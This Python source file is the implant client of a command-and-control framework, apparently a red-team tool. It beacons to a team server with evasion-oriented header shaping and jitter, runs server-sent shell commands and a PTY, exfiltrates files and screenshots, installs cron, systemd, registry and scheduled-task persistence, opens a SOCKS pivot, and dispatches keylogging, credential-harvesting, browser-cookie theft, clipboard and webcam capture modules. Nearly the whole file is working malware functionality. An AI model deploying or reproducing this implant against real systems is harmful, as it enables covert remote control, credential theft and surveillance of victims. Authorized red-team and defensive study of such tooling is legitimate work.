import atexit
import signal
import sys
import time
from os import getenv, uname, path
from time import time as _time
from requests import RequestException, Session
from pyzipper import AESZipFile, ZIP_LZMA, WZ_AES

from c2.crypto.encryption import create_cipher
from c2.client.beacon import jittered_sleep
from c2.client.commands import run_shell_command, change_directory
from c2.client.pty_shell import PTYSession
from c2.transport.mtls import client_session_from_config
from c2.transport.selection import (
    TRANSPORT_WEBSOCKET,
    transport_type,
    websocket_port,
    websocket_url,
)
from config import Config, ensure_config, get_port
from config.profile_handler import (
    build_request_headers,
    build_uri,
    load_profile,
    resolve_profile_name,
)
from c2.version import version_label

# Module-level SOCKS proxy instance (shared across beacon iterations)
_socks_proxy = None

# Module-level WebSocket client, set when `transport.type` selects it. It lives
# beside _socks_proxy so the single atexit hook can close it: the pinned rule is
# that every exit path shares one cleanup implementation.
_websocket_client = None


def _shutdown_resources(pty_session) -> None:
    """Release everything the implant may have started.

    Called from `client kill`, from a SIGTERM, and from Ctrl-C. Keeping one
    implementation means the three paths cannot drift: an earlier version closed
    the PTY only on `client kill`, so SIGTERM (what systemd and docker send)
    orphaned the forked shell and left the SOCKS listener running. The WebSocket
    connection joins them here for the same reason — a half-open socket to the
    team server outlives the process that owned it.
    """
    global _socks_proxy, _websocket_client

    if pty_session is not None:
        try:
            pty_session.close()
        except (OSError, ValueError):
            pass

    if _websocket_client is not None:
        try:
            _websocket_client.close()
        except Exception:
            pass
        _websocket_client = None

    if _socks_proxy is not None:
        try:
            _socks_proxy.stop()
        except Exception:
            pass
        _socks_proxy = None


def _install_shutdown_handlers() -> None:
    """Turn SIGTERM into the same clean shutdown as Ctrl-C.

    signal.signal only works on the main thread; when run_client() is called from
    a worker thread (tests, embedding) there is nothing to install and that is
    fine — the caller owns the process.
    """
    def _handler(signum, frame):
        raise KeyboardInterrupt

    for name in ("SIGTERM", "SIGINT", "SIGHUP"):
        sig = getattr(signal, name, None)
        if sig is None:
            continue
        try:
            signal.signal(sig, _handler)
        except (ValueError, OSError):
            # Not the main thread, or the platform refuses it. Not fatal.
            return


def _status_is_success(status: int) -> bool:
    """True for a 2xx HTTP status.

    `requests` raises only on a transport failure; an HTTP error status is a
    normal return value, so callers must check it explicitly rather than assume
    a completed request means the server recorded the result.
    """
    return 200 <= status < 300


def _deliver_result(session, base_url, uri, post_key, encrypted, headers, proxy) -> int:
    """POST one encrypted result and return the HTTP status the server answered.

    The caller owns the "network error must not kill the implant" path; a
    refused result (413/400/404) is a completed request, not an exception, so
    the status comes back for the caller to notice.
    """
    resp = session.post(
        url=f"{base_url}{uri}",
        data={post_key: encrypted},
        headers=headers,
        proxies=proxy if proxy else None,
    )
    return resp.status_code


def get_client_identifier():
    if getenv("OS") == "Windows_NT":
        return getenv("USERNAME", "") + "@" + getenv("COMPUTERNAME", "") + "@" + str(_time())
    elif sys.platform in ("linux", "linux2", "darwin"):
        return getenv("USER", "") + "@" + uname().nodename + "@" + str(_time())
    else:
        return "unknown@unknown@" + str(_time())


def _build_websocket_client(cfg: Config, server_host: str, client_id: str, parsed_profile):
    """Construct the WebSocket command channel from the config.

    Imported here rather than at module scope so an HTTP-only implant never
    needs the optional `websockets` package installed.
    """
    global _websocket_client

    from c2.transport.mtls import client_ssl_context_from_config
    from c2.transport.websocket import WebSocketClient

    ssl_context, pin = client_ssl_context_from_config(cfg)
    url = websocket_url(
        cfg, server_host, websocket_port(cfg), secure=ssl_context is not None
    )
    # The same rotated headers the HTTP beacon sends: a WebSocket handshake is
    # an HTTP request, and an implant that suddenly presents a default
    # `Python/3.x websockets` User-Agent is trivially distinguishable.
    headers = build_request_headers(parsed_profile, "request", cfg)
    client = WebSocketClient(
        url,
        cfg.encryption.key,
        client_id,
        ssl_context=ssl_context,
        pinned_fingerprint=pin,
        headers=headers,
        reconnect_delay=max(1.0, float(cfg.beacon.sleep_seconds)),
    )
    _websocket_client = client
    return client


def run_client(
    config: str | Config | None = None,
    host: str | None = None,
    port: int | None = None,
    profile: str | None = None,
) -> None:
    cfg = ensure_config(config)
    cipher = create_cipher(cfg.encryption.key)
    beacon = cfg.beacon

    profile_name = resolve_profile_name(profile, cfg)
    parsed_profile = load_profile(profile_name) if profile_name else None

    server_host = host or cfg.get("network", {}).get("c2_server") or "localhost"
    server_port = get_port(cfg, port)

    # One session for every request. With mTLS enabled it carries the client
    # certificate and the optional pin, and the scheme becomes https; otherwise
    # it behaves like a plain requests session and the wire format is unchanged.
    mtls_session = client_session_from_config(cfg)
    session = mtls_session if mtls_session is not None else Session()
    scheme = "https" if mtls_session is not None else "http"
    base_url = f"{scheme}://{server_host}:{server_port}"
    client_id = get_client_identifier()
    encrypted_client = cipher.encrypt(client_id.encode()).decode()

    proxy = {}
    if cfg.get("http", {}).get("proxy"):
        proxy = {"http": cfg.http.proxy, "https": cfg.http.proxy}

    pty_session = PTYSession() if sys.platform != "win32" else None

    _install_shutdown_handlers()
    # atexit rather than try/finally around the beacon loop: the loop is ~270
    # lines and the three ways out (client kill, Ctrl-C, SIGTERM) all end in
    # normal interpreter shutdown. The closure reads pty_session at exit time, so
    # it still sees a PTY created after `client pty start` replaced the object.
    atexit.register(lambda: _shutdown_resources(pty_session))

    # transport.type decides only how a command arrives and how output goes
    # back; the dispatch chain below never learns which one is in use.
    transport = transport_type(cfg)
    ws_client = _build_websocket_client(
        cfg, server_host, client_id, parsed_profile
    ) if transport == TRANSPORT_WEBSOCKET else None

    channel = f"websocket {ws_client.url}" if ws_client else base_url
    print(f"C2 client beaconing to {channel} every ~{beacon.sleep_seconds}s "
          f"(id {client_id}). Press Ctrl-C to stop.", flush=True)
    connected = False
    warned_unreachable = False
    warned_bad_key = False

    def build_headers(request_type="request"):
        """Build request headers with profile rotation applied."""
        return build_request_headers(parsed_profile, request_type, cfg)

    def get_uri(request_type, append=None):
        """Get URI for a request type with profile shaping."""
        return build_uri(parsed_profile, request_type, append, cfg)

    def post_output(message: str, request_type: str = "response"):
        if ws_client is not None:
            # Results travel on the socket that delivered the command. On a
            # dropped connection the result is lost exactly as the HTTP path
            # loses one when its POST raises, and the implant reconnects on the
            # next poll — mixing transports here would let a broken WebSocket
            # path hide behind a working HTTP one.
            if not ws_client.post_output(message, request_type):
                print("websocket closed before the result could be sent", flush=True)
            return
        try:
            encrypted = cipher.encrypt(message.encode())
            uri = get_uri(request_type)

            if parsed_profile:
                post_key = parsed_profile.get("http", {}).get(request_type, {}).get("post_key", cfg.http.response_key)
            else:
                post_key = cfg.http.response_key

            status = _deliver_result(
                session, base_url, uri, post_key, encrypted,
                build_headers(request_type), proxy,
            )
            if not _status_is_success(status):
                print(
                    f"server refused the result (HTTP {status}); it was not recorded",
                    flush=True,
                )
        except RequestException:
            pass

    def get_filename(cmd: str) -> str | None:
        parts = cmd.split()
        if len(parts) < 3:
            post_output(f"You must enter a filename after {cmd}.")
            return None
        return " ".join(parts[2:]).replace("\\", "/")

    def poll_http() -> str | None:
        """One HTTP beacon: the decrypted command, or None.

        None means "nothing to do this cycle" — delivered, unreachable, refused
        or undecryptable alike — and the caller applies the jittered sleep. The
        warning flags stay here so HTTP keeps the diagnostics it always had.
        """
        nonlocal connected, warned_unreachable, warned_bad_key

        cmd_uri = get_uri("request", append=encrypted_client)
        cmd_headers = build_headers("request")
        try:
            resp = session.get(
                url=f"{base_url}{cmd_uri}",
                headers=cmd_headers,
                proxies=proxy if proxy else None,
                timeout=30,
            )
            if not connected:
                connected = True
                print(
                    f"connected to {base_url} (polling every ~{beacon.sleep_seconds}s, "
                    f"{version_label()})",
                    flush=True,
                )
            if resp.status_code == 400 and not warned_bad_key:
                warned_bad_key = True
                print(
                    "server rejected the beacon (HTTP 400): it could not decrypt our "
                    "identity - check that client and server use the same encryption.key.",
                    flush=True,
                )
            if resp.status_code == 404:
                return None
        except RequestException as exc:
            if not warned_unreachable:
                warned_unreachable = True
                print(f"cannot reach {base_url} yet ({exc.__class__.__name__}); still retrying.", flush=True)
            return None

        try:
            return cipher.decrypt(resp.content).decode()
        except Exception:
            return None

    while True:
        if ws_client is not None:
            # The socket blocks for command_timeout internally, so a None result
            # is already rate-limited; adding the beacon sleep on top would
            # throw away the latency a persistent connection buys.
            command = ws_client.next_command()
            if command is None:
                continue
        else:
            command = poll_http()
            if command is None:
                jittered_sleep(beacon.sleep_seconds, beacon.jitter_percent)
                continue

        # --- Command dispatch ---
        if command.startswith("cd "):
            directory = command[len("cd "):]
            ok, msg = change_directory(directory)
            if ok:
                post_output(msg, "cwd_response")
            else:
                post_output(msg)

        elif command.startswith("client download"):
            filepath = get_filename(command)
            if filepath is None:
                continue
            filename = path.basename(filepath)
            encrypted_fp = cipher.encrypt(filepath.encode()).decode()
            file_uri = get_uri("file_request", append=encrypted_fp)
            try:
                with session.get(
                    url=f"{base_url}{file_uri}",
                    stream=True,
                    headers=build_headers("file_request"),
                    proxies=proxy if proxy else None,
                ) as resp:
                    if resp.status_code == 200:
                        with open(filename, "wb") as f:
                            f.write(cipher.decrypt(resp.content))
                        post_output(f"{filename} is now on {client_id}.\n")
                    elif resp.status_code == 413:
                        post_output(f"{filename} was refused by the server (over the size limit).\n")
                    else:
                        post_output(f"{filename} was not found on the c2 server.\n")
            except (FileNotFoundError, PermissionError, OSError):
                post_output(f"Unable to write {filename} to disk.\n")

        elif command.startswith("client upload"):
            filepath = get_filename(command)
            if filepath is None:
                continue
            _upload_file(
                session, base_url, filepath, cipher,
                get_uri, build_headers, proxy, post_output,
            )

        elif command.startswith("client zip"):
            filepath = get_filename(command)
            if filepath is None:
                continue
            filename = path.basename(filepath)
            try:
                with AESZipFile(f"{filepath}.zip", "w", compression=ZIP_LZMA, encryption=WZ_AES) as zf:
                    zf.setpassword(cfg.encryption.zip_password.encode() if isinstance(cfg.encryption.zip_password, str) else cfg.encryption.zip_password)
                    if path.isdir(filepath):
                        post_output(f"{filepath} is a directory. Only files can be zipped.\n")
                    else:
                        zf.write(filepath, filename)
                        post_output(f"{filepath} is now zip-encrypted.\n")
            except (FileNotFoundError, PermissionError, OSError):
                post_output(f"Unable to access {filepath}.\n")

        elif command.startswith("client unzip"):
            filepath = get_filename(command)
            if filepath is None:
                continue
            try:
                with AESZipFile(filepath) as zf:
                    zf.setpassword(cfg.encryption.zip_password.encode() if isinstance(cfg.encryption.zip_password, str) else cfg.encryption.zip_password)
                    zf.extractall(path.dirname(filepath))
                    post_output(f"{filepath} is now unzipped and decrypted.\n")
            except (FileNotFoundError, PermissionError, OSError):
                post_output(f"Unable to access {filepath}.\n")

        elif command.startswith("client pty"):
            if command.startswith("client pty start"):
                if pty_session is None:
                    pty_session = PTYSession()
                pty_session.start()
                post_output("PTY session started.\n")
            elif command.startswith("client pty close"):
                if pty_session:
                    pty_session.close()
                    pty_session = None
                post_output("PTY session closed.\n")
            else:
                pty_cmd = command[len("client pty "):].strip()
                if pty_cmd and pty_session:
                    output = pty_session.send_command(pty_cmd)
                    post_output(output + "\n")
                else:
                    post_output("Usage: client pty start|close|<command>\n")

        elif command.startswith("client socks"):
            _handle_socks_proxy(command, post_output)

        elif command.startswith("client persist"):
            _handle_persistence(command, cfg, post_output)

        elif command.startswith("client module"):
            _handle_module(command, post_output)

        elif command.startswith("client scan"):
            _handle_module_cmd("portscan", command[len("client scan"):], post_output)

        elif command.startswith("client screenshot"):
            _handle_screenshot(
                command, base_url, cipher, post_output, get_uri, build_headers,
                proxy, session=session,
            )

        elif command.startswith("client keylog"):
            _handle_module_cmd("keylogger", command[len("client keylog"):], post_output)

        elif command.startswith("client credharvest"):
            _handle_module_cmd("credharvest", command[len("client credharvest"):], post_output)

        elif command.startswith("client rportfwd"):
            _handle_module_cmd("rportfwd", command[len("client rportfwd"):], post_output)

        elif command.startswith("client p2p"):
            _handle_module_cmd("p2p_pivot", command[len("client p2p"):], post_output)

        elif command.startswith("client dns"):
            _handle_module_cmd("dns_tunnel", command[len("client dns"):], post_output)

        elif command.startswith("client multiop"):
            _handle_module_cmd("multi_op", command[len("client multiop"):], post_output)

        elif command.startswith("client enum"):
            _handle_module_cmd("enum_local", command[len("client enum"):], post_output)

        elif command.startswith("client cookies"):
            _handle_module_cmd("browser_cookies", command[len("client cookies"):], post_output)

        elif command.startswith("client clipboard"):
            _handle_module_cmd("clipboard_monitor", command[len("client clipboard"):], post_output)

        elif command.startswith("client host_discovery"):
            _handle_module_cmd("host_discovery", command[len("client host_discovery"):], post_output)

        elif command.startswith("client privesc"):
            _handle_module_cmd("privesc_detect", command[len("client privesc"):], post_output)

        elif command.startswith("client webcam"):
            _handle_module_cmd("webcam_capture", command[len("client webcam"):], post_output)

        elif command.startswith("client ad_enum"):
            _handle_module_cmd("ad_enum", command[len("client ad_enum"):], post_output)

        elif command.startswith("client alias"):
            # scripting_api's argv starts with its own verb: ["alias", "list"].
            _handle_module_cmd(
                "scripting_api", "alias " + command[len("client alias"):].strip(), post_output
            )

        elif command.startswith("client exec"):
            _handle_module_cmd(
                "scripting_api", "exec " + command[len("client exec"):].strip(), post_output
            )

        elif command.startswith("client report"):
            # The database is the server's, so this end cannot answer. Say that
            # instead of running the module and printing a path it looked for on
            # the implant, which reads like a broken database rather than the
            # wrong host.
            post_output(
                "activity_report reads the server's SQLite log, which this implant "
                "does not have.\nRun `report [all|sessions|commands|timeline|export]` "
                "at the operator console instead.\n"
            )

        elif command.startswith("client kill"):
            # Acknowledge before tearing the socket down: _shutdown_resources
            # closes the WebSocket, and a result posted afterwards is lost.
            post_output(f"{client_id} has been killed.\n")
            _shutdown_resources(pty_session)
            sys.exit()

        elif command.startswith("client sleep "):
            try:
                delay = float(command.split()[2])
                if delay < 0:
                    raise ValueError
            except (IndexError, ValueError):
                post_output("Enter a positive number for sleep seconds.\n")
            else:
                post_output(f"Sleeping for {delay} seconds.\n")
                time.sleep(delay)
                post_output("Awake.\n")

        elif not command.startswith("client "):
            output = run_shell_command(command)
            post_output(output)

        else:
            post_output(f"Unknown client command: {command}\n")

        if ws_client is None:
            # HTTP's poll pacing. The socket blocks for command_timeout instead,
            # so this would only add dead time to a persistent connection.
            jittered_sleep(beacon.sleep_seconds, beacon.jitter_percent)


def _upload_file(session, base_url, filepath, cipher, get_uri, build_headers, proxy, post_output) -> None:
    """Upload one file and report every outcome through `post_output`.

    `client upload` was the only transfer that stayed silent on success, so the
    activity log's FIFO pairing attached the *next* command's output to the
    upload row. Success, a refused PUT (413/400) and an undeliverable one now
    all produce exactly one result POST.
    """
    filename = path.basename(filepath)
    try:
        with open(filepath, "rb") as f:
            encrypted_file = cipher.encrypt(f.read())
    except (FileNotFoundError, PermissionError, OSError):
        post_output(f"Unable to access {filepath}.\n")
        return

    encrypted_fn = cipher.encrypt(filename.encode()).decode()
    upload_uri = get_uri("file_upload")
    try:
        resp = session.put(
            f"{base_url}{upload_uri}/{encrypted_fn}",
            data=encrypted_file,
            stream=True,
            proxies=proxy if proxy else None,
            headers=build_headers("file_upload"),
        )
    except RequestException:
        post_output(f"Upload of {filename} could not be delivered to the server.\n")
        return

    if _status_is_success(resp.status_code):
        post_output(f"{filename} has been written to the server.\n")
    else:
        post_output(
            f"Upload of {filename} was refused by the server (HTTP {resp.status_code}).\n"
        )


def _handle_socks_proxy(command, post_output):
    """Start/stop SOCKS5 proxy on the implant for pivoting."""
    global _socks_proxy
    parts = command.split()
    if len(parts) < 3:
        post_output("Usage: client socks start [port]|stop\n")
        return

    if parts[2] == "start":
        try:
            port = int(parts[3]) if len(parts) > 3 else 1080
            if not 0 < port < 65536:
                raise ValueError
        except ValueError:
            post_output("Port must be a number between 1 and 65535.\n")
            return
        try:
            from c2.transport.socks_proxy import SOCKSProxy
            if _socks_proxy is None:
                _socks_proxy = SOCKSProxy(bind_port=port)
                _socks_proxy.start()
                post_output(f"SOCKS5 proxy started on port {port}.\n")
            else:
                post_output("SOCKS5 proxy already running.\n")
        except Exception as e:
            post_output(f"Failed to start SOCKS proxy: {e}\n")
    elif parts[2] == "stop":
        if _socks_proxy is not None:
            _socks_proxy.stop()
            _socks_proxy = None
            post_output("SOCKS5 proxy stopped.\n")
        else:
            post_output("No SOCKS5 proxy running.\n")
    else:
        post_output("Usage: client socks start [port]|stop\n")


def _handle_persistence(command, cfg, post_output):
    from c2.modules.persistence import (
        persist_cron, persist_systemd, persist_registry_run,
        persist_scheduled_task,
    )

    parts = command.split()
    if len(parts) < 3:
        post_output("Usage: client persist cron|systemd|registry|task\n")
        return

    method = parts[2]
    if method == "cron":
        ok, msg = persist_cron()
    elif method == "systemd":
        name = parts[3] if len(parts) > 3 else cfg.persistence.systemd_service_name
        ok, msg = persist_systemd(name)
    elif method == "registry":
        ok, msg = persist_registry_run()
    elif method == "task":
        name = parts[3] if len(parts) > 3 else cfg.persistence.task_name
        ok, msg = persist_scheduled_task(name)
    else:
        post_output(f"Unknown persistence method: {method}\n")
        return

    if ok:
        post_output(f"{msg}\n")
    else:
        post_output(f"Persistence failed: {msg}\n")


def _handle_module(command, post_output):
    """Generic module execution via the plugin loader.
    Usage: client module <name> [args...]"""
    parts = command.split()
    if len(parts) < 3:
        post_output("Usage: client module <name> [args...]\n")
        return

    module_name = parts[2]
    module_args = parts[3:] if len(parts) > 3 else []

    try:
        from c2.modules.loader import ModuleLoader
        loader = ModuleLoader()
        result = loader.execute(module_name, module_args)
        post_output(f"(module: {module_name})\n{result}\n")
    except Exception as e:
        post_output(f"Module error: {e}\n")


def _handle_screenshot(command: str, base_url: str, cipher, post_output, get_uri, build_headers, proxy, session=None):
    """Capture screenshot and exfiltrate to server."""
    args = command.split()[2:] if len(command.split()) > 2 else []
    output_path = " ".join(args) if args else None
    
    try:
        from c2.modules.screenshot import capture_screenshot
        import os
        
        path = capture_screenshot(output_path)
        size_kb = os.path.getsize(path) / 1024
        filename = os.path.basename(path)
        
        with open(path, "rb") as f:
            encrypted_file = cipher.encrypt(f.read())
        
        encrypted_fn = cipher.encrypt(filename.encode()).decode()
        upload_uri = get_uri("file_upload")

        client_ = session if session is not None else Session()
        client_.put(
            f"{base_url}{upload_uri}/{encrypted_fn}",
            data=encrypted_file,
            stream=True,
            proxies=proxy if proxy else None,
            headers=build_headers("file_upload"),
        )
        
        try:
            os.unlink(path)
        except OSError:
            pass
        
        post_output(f"Screenshot captured and uploaded: {filename} ({size_kb:.1f} KB)\n")
        
    except Exception as e:
        post_output(f"Screenshot failed: {e}\n")


def _handle_module_cmd(module_name: str, args_str: str, post_output):
    """Execute a known module with parsed args."""
    args = args_str.split() if args_str else []
    try:
        from c2.modules.loader import ModuleLoader
        loader = ModuleLoader()
        result = loader.execute(module_name, args)
        post_output(f"({module_name}) {result}\n")
    except Exception as e:
        post_output(f"{module_name} error: {e}\n")

